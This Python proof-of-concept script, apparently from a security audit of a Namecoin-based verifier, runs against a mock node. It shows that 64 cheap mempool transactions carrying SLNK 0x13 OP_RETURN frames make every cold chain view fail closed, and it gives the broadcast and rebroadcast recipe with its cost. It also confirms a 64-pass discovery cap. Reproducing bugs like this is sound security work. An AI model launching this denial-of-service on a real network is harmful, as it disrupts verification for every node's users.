#!/usr/bin/env python3
"""CUSTODY-07 — `ColdNamecoinObserver.build_chain_view` runs its "cold discovery of self-describing 0x13 chains"
over EVERY collected transaction, which includes the node's WHOLE mempool: an unauthenticated third party can
(a) make every cold verification on every node fail closed `CHAIN_UNHEALTHY`, and (b) force every verifier to
download arbitrary foreign name histories on every call.

Claim
-----
`collected_txs` is seeded with all mempool transactions. Step 4b then decodes the SLNK frame of every collected tx
and, for each `0x13` frame, fetches `b2_reg_txid`; if that output is an `OP_NAME_FIRSTUPDATE`, it runs a full
`name_history` discovery for that name. No authorship, no relation to the wire objects being verified, no check
that the frame sits on a name update at all. When `len(name_registrations) >= max_hint_names` (default 64) the
adapter sets `rebind_budget_exhausted` -> `node_reachable = False` -> the verifier refuses `CHAIN_UNHEALTHY`.

Attack: broadcast 64 ordinary transactions, each with one 82-byte `SLNK 0x13` OP_RETURN (standard: <= 83 bytes, one
data carrier per tx) naming 64 distinct existing name registrations. While they sit in the mempool every cold
`build_chain_view` on the network fails closed; re-broadcast 64 fresh ones after each block (~0.01 NMC/block).
A single such tx naming a name with a huge history is an RPC amplifier for every verifier.

Also shown: the discovery loop is hard-capped at 64 passes (`max(1, min(64, max_hint_names))`), so a lawful
origin with > 64 chained voluntary rebinds is `CHAIN_UNHEALTHY` forever in the cold path even with
`max_hint_names` raised, while the verifier itself allows 256 rebinds and prose names no such limit.

Citations (tag v1.0.0-draft.19)
--------------------------------
* tools/nc_rpc_adapter.py:1779-1790   mempool txs -> `collected_txs = dict(mempool_txs)`
* tools/nc_rpc_adapter.py:1969-2037   step 4b loops over `list(collected_txs.values())`, discovers b2 names
* tools/nc_rpc_adapter.py:1971        `max_reb_passes = max(1, min(64, max_hint_names))`
* tools/nc_rpc_adapter.py:2027-2029   budget exhausted
* tools/nc_rpc_adapter.py:2152-2159   `node_reachable` false when `rebind_budget_exhausted`
* spec/SPEC-02-ledger-and-names.md:63 `node_reachable == true` REQUIRED else CHAIN_UNHEALTHY
* spec/SPEC-02-ledger-and-names.md:250 frames on non-owner-authored transactions are "completely inert"
* spec/SPEC-02-ledger-and-names.md:297 "Block and mempool scanners ... MUST index tracked outpoints first and parse
                                        only transactions spending tracked seals."
* CHANGELOG.md:25                      D19-FIX-04 claims the cold observer's third-party DoS classes were fixed
"""
from __future__ import annotations

import argparse
import hashlib
import sys
from pathlib import Path
from typing import Any


def _find_repo(start: Path) -> Path:
    for p in [start, *start.parents]:
        if (p / "tools" / "seallink_verifier.py").is_file():
            return p
    raise SystemExit("repo root (tools/seallink_verifier.py) not found; pass --repo")


_ap = argparse.ArgumentParser()
_ap.add_argument("--repo")
_args = _ap.parse_args()
REPO = Path(_args.repo).resolve() if _args.repo else _find_repo(Path(__file__).resolve().parent)
sys.dont_write_bytecode = True
sys.path.insert(0, str(REPO / "tools"))

import seallink_ref as sl  # noqa: E402
import seallink_verifier as sv  # noqa: E402
import nc_rpc_adapter as nca  # noqa: E402

TIP = 300
FAKE_SIG = "30440220" + "11" * 32 + "0220" + "22" * 32 + "01"


def h32(label: str) -> str:
    return hashlib.sha256(("custody-07-" + label).encode()).hexdigest()


class MockNode:
    """Minimal read-only Namecoin Core RPC surface used by ColdNamecoinObserver."""

    def __init__(self) -> None:
        self.blocks = {h: h32(f"blk-{h}") for h in range(TIP + 1)}
        self.by_hash = {v: k for k, v in self.blocks.items()}
        self.txs: dict[str, dict[str, Any]] = {}
        self.hist: dict[str, list[dict[str, Any]]] = {}
        self.mempool: list[str] = []
        self.calls: dict[str, int] = {}

    @staticmethod
    def key(label: str) -> tuple[str, bytes]:
        pk = sl.compressed_pubkey(sl.deterministic_privkey("custody-07:" + label))
        return pk, sl.compile_script_policy({"kind": "key", "pk": pk})[0]

    def conf_tx(self, txid: str, h: int, vin: list[dict[str, Any]], vout: list[dict[str, Any]]) -> None:
        self.txs[txid] = {"txid": txid, "version": 0x7100, "blockhash": self.blocks[h], "confirmations": TIP - h + 1, "vin": vin, "vout": vout}

    def add_name(self, name: str, n_updates: int, frame_on_last: bytes | None = None) -> str:
        pk, spk = self.key(name)
        fu = h32("fu-" + name)
        self.conf_tx(fu, 100, [], [{"n": 0, "value": 0.01, "scriptPubKey": {"hex": sl.encode_name_output("NAME_FIRSTUPDATE", spk, name=name.encode(), rand=b"\x07" * 20, value=b"{}").hex()}}])
        hl = [{"txid": fu, "vout": 0, "height": 100}]
        prev = fu
        for i in range(n_updates):
            u = h32(f"u-{name}-{i}")
            vout = [{"n": 0, "value": 0.01, "scriptPubKey": {"hex": sl.encode_name_output("NAME_UPDATE", spk, name=name.encode(), value=b"{}").hex()}}]
            if frame_on_last is not None and i == n_updates - 1:
                vout.append({"n": 1, "value": 0, "scriptPubKey": {"hex": frame_on_last.hex()}})
            self.conf_tx(u, 110 + i, [{"txid": prev, "vout": 0, "scriptSig": {"hex": ""}, "txinwitness": [FAKE_SIG, pk], "sequence": 0xFFFFFFFF}], vout)
            hl.append({"txid": u, "vout": 0, "height": 110 + i})
            prev = u
        self.hist[name] = hl
        return fu

    def rpc(self, method: str, *a: Any) -> Any:
        self.calls[method] = self.calls.get(method, 0) + 1
        if method == "getblockchaininfo":
            return {"chain": "regtest", "blocks": TIP, "headers": TIP, "bestblockhash": self.blocks[TIP], "initialblockdownload": False, "mediantime": 1700000000 + 600 * TIP - 3000}
        if method == "getblockheader":
            h = self.by_hash[a[0]]
            return {"hash": a[0], "height": h, "confirmations": TIP - h + 1, "time": 1700000000 + 600 * h, "mediantime": 1700000000 + 600 * h - 3000}
        if method == "getblockhash":
            if a[0] in self.blocks:
                return self.blocks[a[0]]
            raise RuntimeError("error code: -8 Block height out of range")
        if method == "getindexinfo":
            return {"txindex": {"synced": True, "best_block_height": TIP}}
        if method == "getrawmempool":
            return list(self.mempool)
        if method == "getrawtransaction":
            if a[0] in self.txs:
                return self.txs[a[0]]
            raise RuntimeError("error code: -5 No such mempool or blockchain transaction. Use gettransaction for wallet transactions.")
        if method == "name_history":
            if a[0] in self.hist:
                return self.hist[a[0]]
            raise RuntimeError("error code: -4 name not found")
        raise RuntimeError("unexpected RPC " + method)

    def peer(self, method: str, *a: Any) -> Any:
        if method == "getblockchaininfo":
            return {"chain": "regtest", "blocks": TIP, "bestblockhash": self.blocks[TIP], "initialblockdownload": False}
        if method == "getblockhash":
            return self.blocks[a[0]]
        raise RuntimeError("unexpected peer RPC " + method)

    def build(self, **kw: Any) -> dict[str, Any]:
        self.calls.clear()
        obs = nca.ColdNamecoinObserver(self.rpc, [("peer-a", self.peer)], network="regtest", clock_mode="regtest_deterministic", allow_local_clock_for_testing=True)
        return obs.build_chain_view(**kw)


def main() -> int:
    ver = sv.Tier1Verifier(pinned_network="regtest", pinned_genesis=h32("blk-0"))
    ok = True

    print("== (a) third-party mempool transactions ==")
    node = MockNode()
    node.add_name("id/honest", 2)                      # the only name the honest verifier cares about
    cv0 = node.build(extra_names=["id/honest"])
    base_calls = sum(node.calls.values())
    obs0 = ver.check_chain_observation(sv.ChainView(cv0))
    print(f"baseline: names={sorted(cv0['names'])} node_reachable={cv0['node_reachable']} rpc_calls={base_calls} check_chain_observation={obs0}")

    n_att, hist_len = 64, 40
    fus = [node.add_name(f"d/unrelated-{i:02d}", hist_len) for i in range(n_att)]   # 64 existing registrations of other people
    apk, aspk = node.key("attacker-coin")
    for i, fu in enumerate(fus):
        mt = h32(f"mempool-0x13-{i}")
        frame = sl.encode_opreturn(0x13, h32(f"cand-{i}"), b2_reg_txid_hex=fu, b2_reg_vout=0, delay_blocks=144)
        assert len(frame) == 82
        node.txs[mt] = {   # plain payment tx: no name input/output at all, just one standard 82-byte OP_RETURN
            "txid": mt, "version": 2,
            "vin": [{"txid": h32(f"attacker-utxo-{i}"), "vout": 0, "scriptSig": {"hex": ""}, "txinwitness": [FAKE_SIG, apk], "sequence": 0xFFFFFFFD}],
            "vout": [{"n": 0, "value": 0, "scriptPubKey": {"hex": frame.hex()}}, {"n": 1, "value": 0.5, "scriptPubKey": {"hex": aspk.hex()}}],
        }
        node.mempool.append(mt)
    cv1 = node.build(extra_names=["id/honest"])
    att_calls = sum(node.calls.values())
    obs1 = ver.check_chain_observation(sv.ChainView(cv1))
    print(f"with {n_att} unconfirmed stranger txs carrying SLNK 0x13 frames:")
    print(f"   names discovered={len(cv1['name_registrations'])} node_reachable={cv1['node_reachable']} rpc_calls={att_calls} (name_history={node.calls.get('name_history', 0)}, getrawtransaction={node.calls.get('getrawtransaction', 0)})")
    print(f"   Tier1Verifier.check_chain_observation -> {obs1}")
    node.mempool[:] = node.mempool[:1]
    cv2 = node.build(extra_names=["id/honest"])
    one_calls = sum(node.calls.values())
    print(f"with ONE such mempool tx: names={sorted(cv2['names'])} node_reachable={cv2['node_reachable']} rpc_calls={one_calls} (x{one_calls / base_calls:.1f} vs baseline; grows with the victim-unrelated name's history length)")
    ok = ok and obs0 is None and cv0["node_reachable"] is True and cv1["node_reachable"] is False and obs1 == "CHAIN_UNHEALTHY"
    ok = ok and "d/unrelated-00" in cv2["names"] and one_calls > 5 * base_calls

    print("== (b) lawful 70-hop voluntary rebind chain vs the hard-coded 64-pass discovery cap ==")
    node2 = MockNode()
    hops = 70
    names = [f"id/hop-{i:02d}" for i in range(hops + 1)]
    fu_next = node2.add_name(names[hops], 1)
    for i in range(hops - 1, -1, -1):                   # name i carries a confirmed 0x13 pointing at name i+1
        fr = sl.encode_opreturn(0x13, h32(f"hop-cand-{i}"), b2_reg_txid_hex=fu_next, b2_reg_vout=0, delay_blocks=144)
        fu_next = node2.add_name(names[i], 1, frame_on_last=fr)
    cv3 = node2.build(extra_names=[names[0]], max_hint_names=1000)
    print(f"   chain of {hops} confirmed 0x13 hops, max_hint_names=1000: discovered={len(cv3['name_registrations'])} node_reachable={cv3['node_reachable']}")
    cv4 = node2.build(extra_names=[names[10]], max_hint_names=1000)
    print(f"   same chain entered 10 hops later (60 hops left)        : discovered={len(cv4['name_registrations'])} node_reachable={cv4['node_reachable']}")
    ok = ok and cv3["node_reachable"] is False and cv4["node_reachable"] is True

    print()
    if ok:
        print("CONFIRMED: 64 stranger mempool txs with SLNK 0x13 OP_RETURNs flip every cold ChainView to node_reachable=False (CHAIN_UNHEALTHY) and one such tx forces foreign name-history downloads; rebind chains longer than 64 hops are unbuildable regardless of max_hint_names")
        return 0
    print("NOT REPRODUCED: see output")
    return 1


if __name__ == "__main__":
    sys.exit(main())
